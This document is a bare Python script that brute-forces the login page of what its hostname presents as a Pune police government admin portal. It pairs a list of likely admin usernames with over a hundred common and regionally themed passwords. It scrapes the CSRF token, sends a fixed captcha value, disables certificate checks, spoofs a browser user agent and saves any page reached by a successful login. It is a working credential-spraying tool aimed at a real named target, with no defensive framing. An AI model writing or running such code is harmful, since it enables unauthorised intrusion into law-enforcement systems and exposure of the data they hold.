import requests, re, time, itertools
requests.packages.urllib3.disable_warnings()
base="https://testadmin.punepolice.gov.in"
users=["admin@punepolice.gov.in","cyber@punepolice.gov.in","police@punepolice.gov.in",
       "info@punepolice.gov.in","admin","cybercell","webadmin","testadmin","root","administrator"]
pwds=["admin","admin123","Admin@123","admin@123","password","Password@123","password123",
"P@ssw0rd","Passw0rd1","123456","12345678","123456789","1234567890","qwerty","welcome",
"Welcome@123","Welcome1","letmein","root","toor","test","test123","Test@123","demo","demo123",
"changeme","admin2024","admin2025","admin2026","pune","pune123","Pune@123","police","police123",
"Police@123","cyber","cyber123","Cyber@123","cybercrime","Cyber@123","india","india123",
"India@123","maharashtra","Maharashtra@1","gov","govindia","Gov@123","@Admin123","Admin@1234",
"Admin123!","admin!","password!","Pass@123","Winter2024","Winter2025","Spring2025","Summer2025",
"Monsoon2025","Diwali2024","Diwali2025","Ganpati2025","Hello123","Namaste123","JaiHind123",
"Bharat@123","bharat","Hindi123","Marathi123","police@123","Police@1234","cpune123","Cpune@123",
"dcp@123","AddlCP@123","admin#123","Admin#123","admin$123","Admin$123","Qwerty@123","Abc@1234",
"Abcd@123","Zxcv@123","Asdq@123","Pw@12345","P@ssw0rd1","Passw0rd@123","Welcome@1234",
"Test@1234","Demo@123","Root@123","toor123","admin1234","admin12345","a123456789","aa123456789",
"1q2w3e4r","1q2w3e4r5t","qwerty123","qwertyuiop","asdfghjkl","zxcvbnm","111111","000000",
"123123","112233","abc123","abcd1234","guest","guest123","user","user123","staff","staff123",
"office","office123","frontdesk","reception","control","controlroom","100","112","1091"]
s=requests.Session(); s.verify=False
s.headers.update({"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0"})
hits=[]
combos=list(itertools.product(users,pwds))
print(f"spraying {len(combos)} combos...")
for i,(u,p) in enumerate(combos,1):
    try:
        r=s.get(base+"/login",timeout=15)
        tok=re.search(r'name="_token" value="([^"]+)"',r.text).group(1)
        r2=s.post(base+"/login",data={"_token":tok,"email":u,"password":p,"captcha":"abc123"},timeout=20,allow_redirects=True)
        title=re.search(r"<title>([^<]*)</title>",r2.text)
        title=title.group(1).strip() if title else ""
        if r2.status_code==200 and title and title!="Login":
            hits.append((u,p,title,r2.url))
            print(f"[{i}] *** HIT {u}/{p} title={title!r} url={r2.url}")
            open("bigspray_hit.html","w").write(r2.text)
        elif i%50==0: print(f"[{i}/{len(combos)}] no hits yet")
    except Exception as e:
        print(f"[{i}] ERR {str(e)[:60]}")
    time.sleep(1.2)
print("DONE. hits:",len(hits))
for h in hits: print(h)
